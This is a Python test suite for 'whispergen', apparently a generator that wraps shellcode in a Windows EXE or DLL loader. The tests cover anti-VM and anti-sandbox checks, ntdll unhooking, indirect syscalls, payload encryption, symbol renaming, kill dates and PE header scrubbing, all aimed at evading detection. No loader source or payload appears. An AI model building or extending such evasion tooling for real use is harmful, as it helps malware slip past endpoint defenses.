        for name in wf.VM_VENDOR_STRINGS + ["KVMKVMKVM", "VMwareVMware", "VBoxVBoxVBox", "XenVMMXenVMM", "explorer.exe"]:
            self.assertNotIn(name.encode(), src.encode() + wf.render_header(gen(["--seed", "4", "--key", KEY.hex(), "--anti-vm", "--anti-parent"])).encode(), name)
        hv = parse_c_u32_array(src, "WL_HV_VENDOR_HASHES")
        self.assertEqual(hv, tuple(wf.crc32b(v) for v in wf.HV_VENDOR_STRINGS))
        self.assertEqual(hv[:4], (0x908B7DE0, 0x38A15341, 0x1C3EA8BB, 0x767EB3AD))    # KVM, VMware, VBox, XenVMMXenVMM
        self.assertEqual(len(set(hv)), len(hv))

    def test_allocation_candidates(self):
        d = gen(["--seed", "1", "--key", KEY.hex()])
        c = d["candidates"]
        self.assertEqual(len(c), 19)
        self.assertTrue(all(v % 0x10000 == 0 for v in c))
        self.assertTrue(0x10000000 <= c[0] < 0x80000000)
        self.assertEqual(sorted(c[1:]), sorted(wf.ORIGINAL_CANDIDATES[1:]))
        self.assertEqual(gen(["--seed", "1", "--key", KEY.hex(), "--no-addr-random"])["candidates"], wf.ORIGINAL_CANDIDATES)
        self.assertTrue(all(v % 0x10000 == 0 for v in wf.ORIGINAL_CANDIDATES))
        self.assertTrue(gen(["--seed", "2", "--key", KEY.hex()])["candidates"][0] != c[0])


class Cli(ScratchDir):
    def assertUsage(self, args, message):
        code, _, err = run_cli(args)
        self.assertEqual(code, 2, (args, err))
        self.assertIn(message, err)
        return err

    def test_help_groups(self):
        code, out, err = run_cli(["--help"])
        self.assertEqual(code, 0, err)
        for group in ("options:", "behaviour:", "heuristic:", "static:"):
            self.assertIn(group, out)
        for flag in ("--shellcode", "--dll", "--exe", "--console", "--exports", "--no-encrypt", "--selftest", "--sleep-base", "--timeout",
                     "--no-harden", "--anti-vm", "--anti-parent", "--anti-sandbox", "--unhook-ntdll", "--debug", "--rename",
                     "--seed", "--hash-algo", "--preset"):
            self.assertIn(flag, out)
        self.assertNotIn("--gui", out)                                     # the windowless form is the default; --console is the opt-out
        self.assertIn("{crc32,djb2,fnv1a,jenkins,random}", out)
        self.assertNotIn("\x1b[", out)                                     # not a TTY: one-line fallback
        self.assertIn(f"whispergen {wf.__version__}", out)
        self.assertIn("RWX fallback", out)

    def test_validation_errors(self):
        empty = self.tmp / "empty.bin"
        empty.write_bytes(b"")
        bad = self.tmp / "bad.bin"
        bad.write_bytes(b"\x00")
        self.assertUsage(["-o", str(self.tmp / "no-payload-yet"), "--target", "a.exe,b.exe"], "exactly one --target")   # no --shellcode is valid now
        self.assertUsage(["--shellcode", str(empty)], "file is empty")
        self.assertUsage(["--shellcode", "missing.bin"], "is not a file")
        self.assertUsage(["--shellcode", str(bad), "--key", "zz"], "64 hex")
        self.assertUsage(["--shellcode", str(bad), "--hash-seed", "12"], "8 hex")
        self.assertUsage(["--shellcode", str(bad), "--hash-algo", "so"], "invalid choice")
        self.assertUsage(["--shellcode", str(bad), "--sleep", "10-5"], "MAX must be >= MIN")
        self.assertUsage(["--shellcode", str(bad), "--sleep", "fast"], "expected N or N-M")
        self.assertUsage(["--shellcode", str(bad), "--chunk-delay", "9-1"], "MAX must be >= MIN")
        self.assertUsage(["--shellcode", str(bad), "--target", "a.exe,b.exe"], "exactly one --target")
        self.assertUsage(["--shellcode", str(bad), "--min-cpus", "2"], "requires --anti-sandbox")
        self.assertUsage(["--shellcode", str(bad), "--anti-sandbox", "--min-uptime", "-5"], "negative")
        self.assertUsage(["--shellcode", str(bad), "--exe-name", "bad name!"], "--exe-name")
        self.assertUsage(["--shellcode", str(bad), "--exe-name", ".exe"], "--exe-name")
        self.assertUsage(["--shellcode", str(bad), "--target", "\u00fc.exe"], "--target")
        self.assertUsage(["--shellcode", str(bad), "--exclude", "x,y", "-o", str(self.tmp)], "is not empty")
        self.assertUsage(["--shellcode", str(bad), "--killdate", "2027-01-01", "--notbefore", "2027-02-01"], "--killdate")
        self.assertUsage(["--shellcode", str(bad), "--killdate", "2027-13-01"], "YYYY-MM-DD")
        self.assertUsage(["--shellcode", str(bad), "--os-build", "26200-19041"], "MAX must be >= MIN")
        self.assertUsage(["--shellcode", str(bad), "--os-build", "0"], "MAX must not be 0")
        self.assertUsage(["--pe", "missing.exe"], "is not a file")
        self.assertUsage(["--shellcode", str(bad), "--timeout", "10"], "100..3600000")
        self.assertUsage(["--shellcode", str(bad), "--exe", "--exports", "Run"], "only applies to the DLL")
        self.assertUsage(["--shellcode", str(bad), "--exe", "--autostart"], "only applies to the DLL")
        self.assertUsage(["--shellcode", str(bad), "--console"], "--console only applies to the EXE form (pass --exe)")
        self.assertUsage(["--shellcode", str(bad), "--exports", "bad name"], "C identifier")
        self.assertUsage(["--shellcode", str(bad), "--exports", "9lives"], "C identifier")
        self.assertUsage(["--shellcode", str(bad), "--exports", "Run,Run"], "duplicate name")
        self.assertUsage(["--shellcode", str(bad), "--exports", "WlDelayMs"], "collides with a template symbol")
        self.assertUsage(["--shellcode", str(bad), "--exports", "WL_DEBUG"], "collides with a template symbol")
        self.assertUsage(["--shellcode", str(bad), "--parent", "cmd.exe"], "requires --anti-parent")
        self.assertUsage(["--shellcode", str(bad), "--rename", "--in-place"], "--rename rewrites")
        self.assertUsage(["--shellcode", str(bad), "--dll", "--exe"], "not allowed with")
        self.assertUsage(["--shellcode", str(bad), "-o", str(bad)], "is not a directory")
        self.assertUsage(["--shellcode", str(bad), "--exports", "ERROR"], "C keyword")
        self.assertUsage(["--shellcode", str(bad), "--exports", "for"], "C keyword")
        self.assertUsage(["--shellcode", str(bad), "--exports", "DeleteFile"], "C keyword")
        self.assertUsage(["--shellcode", str(bad), "--parent", "p" * 64, "--anti-parent"], "1-63")
        self.assertUsage(["--shellcode", str(bad), "--sleep-base", "3000000000"], "2000000000")
        self.assertUsage(["--shellcode", str(bad), "--sleep", "5000000"], "at most 4294967")
        self.assertUsage(["--shellcode", str(bad), "--chunk-delay", "4294967296"], "at most")
        self.assertUsage(["--shellcode", str(bad), "--flip-delay", "4294967296"], "at most")
        self.assertUsage(["--shellcode", str(bad), "--os-build", "70000"], "65535")
        self.assertUsage(["--shellcode", str(bad), "--anti-sandbox", "--min-ram-gb", "3000000000"], "at most")
        self.assertUsage(["--shellcode", str(bad), "--killdate", "1500-01-01"], "1601")
        self.assertUsage(["--shellcode", str(bad), "--notbefore", "1500-01-01"], "1601")
        self.assertUsage(["--shellcode", ""], "must not be empty")
        for flag in ("--key", "--hash-seed", "--target", "--exclude", "--killdate", "--exe-name", "--cc", "--exports"):
            self.assertUsage(["--shellcode", str(bad), flag, ""], "must not be empty")
        for name in ("..", ".", "-x", ".hidden", "CON", "nul.exe", "com1"):
            self.assertUsage(["--shellcode", str(bad), "--exe-name", name], "--exe-name")
        self.assertUsage(["--shellcode", str(bad), "--seed", "x"], "argument --seed: expected an integer (decimal, 0x, 0o or 0b)")
        # the valid counterparts pass
        for args in (["--shellcode", str(BIN), "--target", "a.exe,b.exe", "--no-context-key", "-o", str(self.tmp / "ok1")],
                     ["--shellcode", str(BIN), "--anti-sandbox", "--min-cpus", "2", "-o", str(self.tmp / "ok2")],
                     ["--shellcode", str(BIN), "--anti-parent", "--parent", "cmd.exe", "--unhook-ntdll", "--sleep-base", "0",
                      "--exports", "Run,Start", "--dll", "--timeout", "300000", "-o", str(self.tmp / "ok3")],
                     ["--shellcode", str(BIN), "--preset", "baseline", "-o", str(self.tmp / "ok4")],
                     ["--shellcode", str(BIN), "--notbefore", "2099-01-01", "-o", str(self.tmp / "ok5")]):
            self.assertEqual(run_cli(args)[0], 0, args)

    def test_banner(self):
        for line in wf.BANNER:
            self.assertEqual(len(line), 83)
            self.assertEqual(line[53:56], "   ")                       # the gap between WHISPER and GEN
        with mock.patch.object(wf.shutil, "get_terminal_size", return_value=os.terminal_size((120, 30))):
            self.assertEqual(wf.banner(color=False).split("\n"), wf.BANNER)   # for a console that prints escape codes as text
            lines = wf.banner().split("\n")
        self.assertEqual(lines[0], f"\x1b[38;2;0;255;120m{wf.BANNER[0]}\x1b[0m")
        self.assertEqual(lines[5], f"\x1b[38;2;0;200;255m{wf.BANNER[5]}\x1b[0m")
        with mock.patch.object(wf.shutil, "get_terminal_size", return_value=os.terminal_size((80, 24))):
            narrow = wf.banner().split("\n")
        self.assertEqual([re.sub(r"\x1b\[[0-9;]*m", "", l) for l in narrow], [l[:53].rstrip() for l in wf.BANNER])
        self.assertNotIn("GEN", "".join(narrow))

    def test_presets(self):
        b = gen(["--preset", "baseline"])
        self.assertEqual((b["seed"], b["key"], b["hash_seed"], b["hash_alg"]), (0, bytes(32), 0, "crc32"))
        self.assertEqual((b["encrypt"], b["anti_sandbox"], b["no_vm"], b["anti_parent"], b["unhook_ntdll"]), (0, 0, 0, 0, 0))
        self.assertEqual((b["stub"]["bytes"], b["candidates"], b["page_order_random"], b["chunk_random"], b["wipe_headers"]),
                         (wf.ORIGINAL_STUB, wf.ORIGINAL_CANDIDATES, 0, 0, 0))
        self.assertEqual((b["sleep_base_ms"], b["sleep_ms"], b["harden_children"], b["is_dll"]), (0, (0, 0), 1, 1))
        h = gen(["--preset", "hardened", "--seed", "3"])
        self.assertEqual((h["anti_sandbox"], h["anti_parent"], h["unhook_ntdll"]), (1, 1, 1))
        self.assertEqual((h["no_vm"], h["sleep_base_ms"], h["sleep_ms"], h["encrypt"]), (0, 3000, (3000, 8000), 1))
        self.assertEqual((h["stub"]["bytes"] == wf.ORIGINAL_STUB, h["page_order_random"], h["wipe_headers"]), (False, 1, 1))
        self.assertEqual((gen(["--preset", "hardened", "--seed", "3", "--sleep-base", "0"])["sleep_base_ms"], 0), (0, 0))   # explicit flags win
        self.assertEqual(gen(["--preset", "baseline", "--anti-vm"])["no_vm"], 1)
        self.assertEqual(gen(["--preset", "hardened", "--hash-algo", "fnv1a"])["hash_alg"], "fnv1a")
        out = self.tmp / "preset"
        self.assertEqual(run_cli(["--preset", "hardened", "-o", str(out), "--seed", "3"])[0], 0)
        self.assertIn("## Symbol map (--rename)", (out / "README.generated.md").read_text())           # the preset renames
        shutil.rmtree(out)
        self.assertEqual(run_cli(["--preset", "hardened", "--no-rename", "-o", str(out), "--seed", "3"])[0], 0)
        self.assertNotIn("## Symbol map", (out / "README.generated.md").read_text())                   # --no-rename turns it off


class Outputs(ScratchDir):
    KEY_ARGS = ["--seed", "0x5151", "--key", KEY.hex()]

    def read_vcxproj(self, out):
        raw = (out / "WhisperLoader" / "WhisperLoader.vcxproj").read_bytes()
        self.assertTrue(raw.startswith(b"\xef\xbb\xbf"))                 # BOM preserved
        return raw.decode("utf-8-sig")

    def check_makefile(self, out, name, link):
        """The emitted Makefile parses and would build <name> from every template source."""
        text = (out / "Makefile").read_text()
        self.assertIn(f"TARGET  := {name}", text)
        self.assertIn(link, text)
        self.assertIn("-std=gnu17", text)                             # RunSyscall() is declared the pre-C23 way
        srcs = text.split("SRCS    :=")[1].split("\n")[0]
        for src in sorted(p.name for p in (REPO / "WhisperLoader").iterdir() if p.suffix in (".c", ".S")):
            self.assertIn(src, srcs, src)                               # every template source feeds the build
        self.assertNotIn(",", srcs.split(",", 1)[1])                    # the addprefix name list is space separated
        if not shutil.which("make"):
            return text                                             # no make on this machine (a stock Windows): the dry runs need it
        r = subprocess.run(["make", "-n", "-C", str(out), "CC=true"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(link, r.stdout)
        link_line = [l for l in r.stdout.strip().splitlines() if not l.startswith("make:")][-1]   # the link step links every object into <name>
        self.assertTrue(link_line.startswith(f"true {link} -o {name} "), link_line)
        for stem in sorted(p.stem for p in (REPO / "WhisperLoader").iterdir() if p.suffix in (".c", ".S")) + ["Generated"]:
            self.assertIn(f"build/{stem}.o", link_line, stem)
        # a plain `make -C DIR` (no CC override): make predefines CC = cc, so the Makefile must set its own
        r = subprocess.run(["make", "-n", "-C", str(out)], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        steps = [l for l in r.stdout.splitlines() if l and not l.startswith("make:") and not l.startswith("mkdir")]
        self.assertTrue(steps and all(l.startswith("x86_64-w64-mingw32-gcc ") for l in steps), r.stdout)
        # the whole generated tree, the copied README included, is free of the RWX names
        hits = [str(p.relative_to(out)) for p in out.rglob("*")
                if p.is_file() and re.search(rb"PAGE_EXECUTE_READWRITE|bReusedRwx|REUSE_RWX", p.read_bytes())]
        self.assertEqual(hits, [])
        return text

    def test_exe_project(self):
        out = self.tmp / "proj"
        code, stdout, _ = run_cli(["--shellcode", str(BIN), "-o", str(out), "--exe", "--exe-name", "foo.exe"] + self.KEY_ARGS)
        self.assertEqual(code, 0, stdout)
        proj = out / "WhisperLoader"
        for name in ("Generated.h", "Generated.c", "Main.c", "WlCrypto.c", "WlCrypto.h", "WlRules.c", "WlRules.h",
                     "Common.h", "DbgMacros.c", "InitializeSyscalls.S", "ReadGadgets.S", "WhisperLoader.vcxproj", "WhisperLoader.vcxproj.filters"):
            self.assertTrue((proj / name).is_file(), name)
        for name in ("WhisperLoader.sln", "Makefile", "README.generated.md"):
            self.assertTrue((out / name).is_file(), name)
        self.assertFalse((proj / "x64").exists())
        self.assertFalse((proj / "__pycache__").exists())
        text = self.read_vcxproj(out)
        for version, toolset in (("18.0", "v145"), ("17.0", "v143")):     # the toolset of the Visual Studio in use
            self.assertIn(f"'$(VisualStudioVersion)' == '{version}'\">{toolset}</PlatformToolset>", text)
        groups = dict(re.findall(r"<ItemDefinitionGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='([^']+)'\">(.*?)</ItemDefinitionGroup>", text, re.S))
        self.assertIn("<GenerateDebugInformation>false</GenerateDebugInformation>", groups["Release|x64"])
        self.assertIn("<GenerateDebugInformation>true</GenerateDebugInformation>", groups["Debug|x64"])
        self.assertEqual(text.count("<TargetName>foo</TargetName>"), 2)                                # Debug|x64 and Release|x64
        self.assertIn("<RuntimeLibrary>MultiThreaded</RuntimeLibrary>", text)
        self.assertEqual(text.count("<ConfigurationType>Application</ConfigurationType>"), 4)
        self.assertNotIn("DynamicLibrary", text)
        self.assertEqual(text.count("<SubSystem>Console</SubSystem>"), 2)                 # the Win32 configurations are left as they are
        self.assertEqual(text.count("<SubSystem>Windows</SubSystem>"), 2)
        for cfg in ("Debug|x64", "Release|x64"):
            self.assertIn("<SubSystem>Windows</SubSystem>\n      <EntryPointSymbol>wmainCRTStartup</EntryPointSymbol>", groups[cfg], cfg)   # a windowless program in both x64 configurations
        self.assertEqual(text.count("<EntryPointSymbol>"), 2)
        hdr = (proj / "Generated.h").read_text()
        self.assertEqual((macro(hdr, "WL_IS_DLL"), macro(hdr, "WL_ENCRYPT"), macro(hdr, "WL_EXPORT_COUNT")), ("0", "1", "0"))
        self.assertEqual(macro(hdr, "WL_EXPORT_FIRST_STR"), 'L""')
        self.assertIn(str(proj), stdout)
        self.assertIn(str(out / "x64" / "Release" / "foo.exe"), stdout)      # msbuild puts it next to the solution
        self.check_makefile(out, "foo.exe", "-municode -mwindows")

        out2 = self.tmp / "dbg"
        self.assertEqual(run_cli(["--shellcode", str(BIN), "-o", str(out2), "--exe", "--debug"] + self.KEY_ARGS)[0], 0)
        groups = dict(re.findall(r"<ItemDefinitionGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='([^']+)'\">(.*?)</ItemDefinitionGroup>", self.read_vcxproj(out2), re.S))
        self.assertIn("<GenerateDebugInformation>true</GenerateDebugInformation>", groups["Release|x64"])
        self.assertEqual(macro((out2 / "WhisperLoader" / "Generated.h").read_text(), "WL_DEBUG"), "1")

    def test_console_project(self):
        """--console is a switch of the link step only: the Makefile's link rule and the subsystem of all four vcxproj
        configurations carry it, every other file is the one the same build writes without it (the windowless default)."""
        windowless, console = self.tmp / "windowless", self.tmp / "console"
        base = ["--shellcode", str(BIN), "--exe", "--seed", "1", "--key", KEY.hex()]
        self.assertEqual(run_cli(base + ["-o", str(windowless)])[0], 0)
        self.assertEqual(run_cli(base + ["--console", "-o", str(console)])[0], 0)
        self.check_makefile(console, "WhisperLoader.exe", "-municode")
        for name in ("Generated.h", "Generated.c"):
            self.assertEqual((console / "WhisperLoader" / name).read_bytes(), (windowless / "WhisperLoader" / name).read_bytes(), name)
        text = self.read_vcxproj(console)
        self.assertEqual(text.count("<SubSystem>Console</SubSystem>"), 4)                 # a console program in all four configurations
        self.assertNotIn("EntryPointSymbol", text)                                        # the CRT's default entry point

    def test_default_out_is_dist(self):
        cwd = os.getcwd()
        os.chdir(self.tmp)
        try:
            self.assertEqual(run_cli(["--shellcode", str(BIN), "--exe-name", "zzz"] + self.KEY_ARGS)[0], 0)
        finally:
            os.chdir(cwd)
        self.assertTrue((self.tmp / "dist" / "zzz" / "WhisperLoader" / "Generated.c").is_file())

    def test_dll_project(self):
        out = self.tmp / "dll"
        self.assertEqual(run_cli(["--shellcode", str(BIN), "-o", str(out), "--exe-name", "bar.dll"] + self.KEY_ARGS)[0], 0)
        proj = out / "WhisperLoader"
        hdr = (proj / "Generated.h").read_text()
        self.assertEqual(macro(hdr, "WL_IS_DLL"), "1")
        self.assertEqual(macro(hdr, "WL_EXPORT_LIST(X)"), "X(Execute)")     # the default export
        self.assertEqual((macro(hdr, "WL_EXPORT_COUNT"), macro(hdr, "WL_EXPORT_FIRST_STR")), ("1", 'L"Execute"'))
        self.assertEqual(int(macro(hdr, "WL_RUNDLL32_HASH"), 16), wf.name_hash("rundll32.exe", int(macro(hdr, "WL_HASH_SEED"), 16)))
        text = self.read_vcxproj(out)
        self.assertIn("<TargetName>bar</TargetName>", text)
        self.assertEqual(text.count("<ConfigurationType>DynamicLibrary</ConfigurationType>"), 2)
        self.assertEqual(text.count("<ConfigurationType>Application</ConfigurationType>"), 2)
        self.assertNotIn("EntryPointSymbol", text)                                   # the template's x64 groups are windowless: a DLL enters through DllMainCRTStartup
        types = dict(re.findall(r"<PropertyGroup Condition=\"'\$\(Configuration\)\|\$\(Platform\)'=='([^']+)'\" Label=\"Configuration\">\s*(?:<TargetName>[^<]*</TargetName>\s*)?<ConfigurationType>(\w+)</ConfigurationType>", text))
        self.assertEqual(types, {"Debug|Win32": "Application", "Release|Win32": "Application", "Debug|x64": "DynamicLibrary", "Release|x64": "DynamicLibrary"})
        self.check_makefile(out, "bar.dll", "-shared")
        # user-named exports, several per build
        out3 = self.tmp / "dll3"
        self.assertEqual(run_cli(["--shellcode", str(BIN), "-o", str(out3), "--exports", "Run,Start", "--autostart"] + self.KEY_ARGS)[0], 0)
        hdr3 = (out3 / "WhisperLoader" / "Generated.h").read_text()
        self.assertRegex(hdr3, r"#define WL_EXPORT_LIST\(X\)\s+X\(Run\) X\(Start\)")
        self.assertEqual((macro(hdr3, "WL_EXPORT_FIRST_STR"), macro(hdr3, "WL_AUTOSTART")), ('L"Run"', "1"))
        # the same seed reproduces the identical files (and every other per-build choice)
        out2 = self.tmp / "dll2"
        self.assertEqual(run_cli(["--shellcode", str(BIN), "-o", str(out2), "--exe-name", "bar.dll"] + self.KEY_ARGS)[0], 0)
        self.assertEqual((proj / "Generated.h").read_bytes(), (out2 / "WhisperLoader" / "Generated.h").read_bytes())
        self.assertEqual((proj / "Generated.c").read_bytes(), (out2 / "WhisperLoader" / "Generated.c").read_bytes())

    def test_in_place_writes_only_generated(self):
        root = self.clone_repo()
        before = {p.relative_to(root): p.read_bytes() for p in root.rglob("*") if p.is_file()}
        with mock.patch.object(wf, "REPO", root), mock.patch.object(wf, "WL_DIR", root / "WhisperLoader"):
            self.assertEqual(run_cli(["--shellcode", str(BIN), "--in-place", "--seed", "0x77", "--key", KEY.hex(), "--exe"])[0], 0)
        after = {p.relative_to(root): p.read_bytes() for p in root.rglob("*") if p.is_file()}
        self.assertEqual(set(after) - set(before), {Path("Makefile"), Path("README.generated.md")})
        self.assertEqual(set(before) - set(after), set())
        changed = {p for p in before if before[p] != after[p]}
        self.assertEqual(changed, {Path("WhisperLoader/Generated.h"), Path("WhisperLoader/Generated.c")})
        self.assertEqual(macro(after[Path("WhisperLoader/Generated.h")].decode(), "WL_DEBUG"), "0")

    def test_committed_default_is_reproduced(self):
        """The repository's own default build (README.generated.md's command) is what the tool writes today, byte for byte."""
        root = self.clone_repo()
        with mock.patch.object(wf, "REPO", root), mock.patch.object(wf, "WL_DIR", root / "WhisperLoader"):
            code, _, err = run_cli(["--in-place", "--exe", "--seed", "1", "--key", "00" * 32])
        self.assertEqual(code, 0, err)
        for name in ("Makefile", "README.generated.md", "WhisperLoader/Generated.h", "WhisperLoader/Generated.c"):
            self.assertEqual((root / name).read_bytes().replace(b"\r\n", b"\n"), (REPO / name).read_bytes().replace(b"\r\n", b"\n"), name)

    def test_readme_generated(self):
        out = self.tmp / "proj"
        args = ["--shellcode", str(BIN), "-o", str(out), "--seed", "9", "--exports", "Execute", "--anti-parent", "--sleep-base", "2500"]
        self.assertEqual(run_cli(args)[0], 0)
        readme = (out / "README.generated.md").read_text()
        self.assertIn("python3 tools/whispergen.py " + " ".join(shlex.quote(a) for a in args), readme)       # the exact command
        for piece in (f"--seed {9}", "Execute", "0x0000000000000009", gen(["--seed", "9"])["key"].hex(), "WhisperLoader.dll",
                      "crc32", "AES-256-CBC", "SPAWN_HARDENED_CHILDREN=1", "TNC_WAIT_TIMEOUT_MS=5000", "--anti-parent",
                      "explorer.exe", "sleep-base=2500", "symbol rename | off", "__ms_vsnprintf", "make -C <this directory>"):
            self.assertIn(piece, readme, piece)
        self.assertNotIn("## Symbol map", readme)

    def test_rename(self):
        out, out2, out3 = self.tmp / "r1", self.tmp / "r2", self.tmp / "r3"
        base = ["--shellcode", str(BIN), "--exports", "Execute,Run"]
        self.assertEqual(run_cli(base + ["-o", str(out), "--seed", "5", "--rename"])[0], 0)
        self.assertEqual(run_cli(base + ["-o", str(out2), "--seed", "5", "--rename"])[0], 0)
        self.assertEqual(run_cli(base + ["-o", str(out3), "--seed", "6", "--rename"])[0], 0)
        proj = out / "WhisperLoader"
        emitted = {p: p.read_text(encoding="utf-8", errors="surrogateescape") for p in proj.iterdir() if p.suffix in wf.EMIT_SUFFIXES}
        self.assertEqual(len(emitted), len([p for p in (REPO / "WhisperLoader").iterdir() if p.suffix in wf.EMIT_SUFFIXES]))
        for sym in TEMPLATE_SYMBOLS:                                      # every template symbol is gone from every file
            self.assertTrue(all(not re.search(rf"\b{sym}\b", t) for t in emitted.values()), sym)
        # the asm labels agree between the GAS and the MASM sources and with their declarations
        for gas, masm, label in (("InitializeSyscalls.S", "InitializeSyscalls.asm", "SetSSn"), ("ReadGadgets.S", "ReadGadgets.asm", "ReadQwordViaGadget")):
            g = re.findall(r"^\s*\.globl\s+(\w+)", emitted[proj / gas], re.M)
            m = re.findall(r"^(\w+) PROC", emitted[proj / masm], re.M)
            self.assertEqual(sorted(g), sorted(m), label)
            self.assertTrue(all(re.search(rf"^{name}:", emitted[proj / gas], re.M) for name in g))
            self.assertTrue(all(re.search(rf"\b{name}\b", emitted[proj / "IndirectSyscalling.h"] + emitted[proj / "ReadThroughGadgets.h"]) for name in g))
        self.assertRegex(emitted[proj / "Main.c"], r"__declspec\(dllexport\) VOID name\(VOID\)")          # the export generator stays callable
        self.assertIn("WL_EXPORT_LIST(WL_EXPORT_ENTRY)", emitted[proj / "Main.c"])
        self.assertRegex(emitted[proj / "Generated.h"], r"#define WL_EXPORT_LIST\(X\)\s+X\(Execute\) X\(Run\)")
        self.assertIn("int wmain(", emitted[proj / "Main.c"].replace("WL_EXPORT_LIST(", ""))             # the EXE entry name is exempt
        self.assertIn("NtCurrentProcess()", emitted[proj / "Main.c"])                                   # system macros are never renamed
        self.assertIn("ntAllocateVirtualMemory", emitted[proj / "Main.c"])                                 # nor struct fields
        self.assertIn("void _pei386_runtime_relocator(void) {}", emitted[proj / "WlCrypto.c"])             # nor CRT hooks
        readme = (out / "README.generated.md").read_text()
        self.assertIn("## Symbol map (--rename)", readme)
        mapping = dict(re.findall(r"^\| `(\w+)` \| `(Wl[A-Z][A-Za-z0-9]{7})` \|$", readme, re.M))
        self.assertGreater(len(mapping), 150)
        self.assertTrue(set(TEMPLATE_SYMBOLS) <= set(mapping), sorted(set(TEMPLATE_SYMBOLS) - set(mapping)))
        self.assertTrue(all(re.fullmatch(r"Wl[A-Z][A-Za-z0-9]{7}", v) for v in mapping.values()))       # 'Wl' + letter + 7 alphanumerics
        self.assertEqual(len(set(mapping.values())), len(mapping))
        for p in proj.iterdir():                                          # same seed -> byte-identical tree, other seed -> other names
            if p.suffix in wf.EMIT_SUFFIXES:
                self.assertEqual(p.read_bytes(), (out2 / "WhisperLoader" / p.name).read_bytes(), p.name)
        self.assertNotEqual((proj / "Main.c").read_bytes(), (out3 / "WhisperLoader" / "Main.c").read_bytes())

    def test_clean_pe(self):
        pe = synthetic_pe()
        path = self.tmp / "synth.exe"
        path.write_bytes(pe)
        info = wf.clean_pe(path, random.Random(1))
        data = path.read_bytes()
        self.assertEqual((info["rich"], info["sections"], info["debug"], info["resource"]), (True, 1, 1, True))
        self.assertEqual(data[0x80:0x100], bytes(0x80))
        self.assertEqual(data[0x100:0x104], b"PE\x00\x00")
        stamp = struct.unpack_from("<I", data, 0x108)[0]
        now = int(datetime.now(timezone.utc).timestamp())
        self.assertTrue(now - 365 * 86400 <= stamp < now)
        sec = 0x118 + 240
        self.assertEqual(struct.unpack_from("<IIII", data, sec + 8), (0x200, 0x1000, 0x200, 0x200))   # the Windows loader maps by these
        self.assertEqual(struct.unpack_from("<I", data, 0x118 + 64)[0], 0)                            # CheckSum
        self.assertEqual(struct.unpack_from("<II", data, 0x118 + 112 + 48), (0, 0))                   # the Debug directory entry
        self.assertEqual(data[0x340:0x35C], bytes(28))                                                # the directory itself
        self.assertEqual(data[0x380:0x390], bytes(16))                                                # and the PDB path it pointed at
        self.assertEqual(struct.unpack_from("<I", data, 0x204)[0], stamp)                             # export directory follows the header
        self.assertEqual(data[0x304:0x308], bytes(4))                                                # the resource directory's timestamp
        struct.pack_into("<II", pe, 0x118 + 112 + 16, 0, 0)                                          # the same image without resources
        path.write_bytes(pe)
        info = wf.clean_pe(path, random.Random(1))
        self.assertEqual((info["resource"], path.read_bytes()[0x304:0x308]), (False, b"\xCE\xFA\xED\xFE"))  # nothing claimed, nothing written
        self.assertEqual(struct.unpack_from("<I", data, 0x118 + 112)[0], 0x1000)                      # the export directory itself stays
        self.assertEqual(struct.unpack_from("<H", data, 0x106)[0], 1)

        plain = self.tmp / "plain.exe"
        plain.write_bytes(b"MZ" + bytes(0x200))
        with self.assertRaises(wf.ScrubError):
            wf.clean_pe(plain, random.Random(1))
        code, _, err = run_cli(["--pe", str(plain)])
        self.assertEqual(code, 4)
        code, out, _ = run_cli(["--pe", str(path)])
        self.assertEqual(code, 0)
        self.assertIn("absent", out)                                      # Rich marker was already removed
        self.assertNotIn("resource timestamp", out)                       # this image has no resources: nothing is claimed

    def test_clean_pe_refuses_broken_files(self):
        """A truncated or corrupt image is refused with a message and left as it was, never patched blindly."""
        cases = {}
        pe = synthetic_pe(); pe[0x3C:0x40] = b"\xff\xff\xff\xff"; cases["e_lfanew 0xFFFFFFFF lies outside"] = pe
        cases["cut off"] = synthetic_pe()[:0x150]
        pe = synthetic_pe(); pe[0x100] = 0; cases["no PE signature"] = pe
        pe = synthetic_pe(); struct.pack_into("<H", pe, 0x114, 100); cases["SizeOfOptionalHeader 100"] = pe
        pe = synthetic_pe(); struct.pack_into("<I", pe, 0x118 + 108, 0x10000); cases["NumberOfRvaAndSizes 65536"] = pe
        pe = synthetic_pe(); struct.pack_into("<H", pe, 0x106, 50); cases["the section table"] = pe
        pe = synthetic_pe(); struct.pack_into("<I", pe, 0x118 + 112, 0x9000); cases["export directory \\(RVA 0x9000\\) is outside"] = pe
        pe = synthetic_pe(); struct.pack_into("<I", pe, 0x118 + 112 + 48, 0x2000); cases["Debug directory \\(RVA 0x2000\\) is outside"] = pe
        path = self.tmp / "broken.exe"
        for message, pe in cases.items():
            path.write_bytes(pe)
            with self.assertRaisesRegex(wf.ScrubError, message, msg=message):
                wf.clean_pe(path, random.Random(1))
            self.assertEqual(path.read_bytes(), pe, message)
            code, _, err = run_cli(["--pe", str(path)])
            self.assertEqual((code, "Traceback" in err), (4, False), message)

    @unittest.skipIf(os.name == "nt", "the mingw-w64 path of --build; Windows builds with msbuild")
    def test_build_without_toolchain_exits_3(self):
        out = self.tmp / "proj"
        with mock.patch.object(wf.shutil, "which", return_value=None):
            code, _, err = run_cli(["--shellcode", str(BIN), "-o", str(out), "--build"] + self.KEY_ARGS)
        self.assertEqual(code, 3)
        self.assertIn("mingw-w64", err)
        self.assertIn(f"make -C {out}", err)
        self.assertTrue((out / "WhisperLoader" / "Generated.h").is_file())   # generation happened before the build step

    @unittest.skipIf(os.name == "nt", "the mingw-w64 path of --build; Windows builds with msbuild")
    def test_build_runs_make_and_scrubs_the_pe(self):
        out = self.tmp / "proj"
        built = {}

        def fake_run(cmd, capture_output, text):
            self.assertEqual(cmd, ["make", "-C", str(out), "CC=x86_64-w64-mingw32-gcc"])
            (out / "WhisperLoader.dll").write_bytes(synthetic_pe())
            built["ran"] = True
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with mock.patch.object(wf.shutil, "which", side_effect=lambda name: {"x86_64-w64-mingw32-gcc": "/usr/bin/x86_64-w64-mingw32-gcc", "make": "/usr/bin/make"}.get(name)), \
                mock.patch.object(wf.subprocess, "run", fake_run):
            code, stdout, _ = run_cli(["--shellcode", str(BIN), "-o", str(out), "--build"] + self.KEY_ARGS)
        self.assertEqual(code, 0, stdout)
        self.assertTrue(built["ran"])
        self.assertIn("PE scrubbed: Rich header present, removed", stdout)
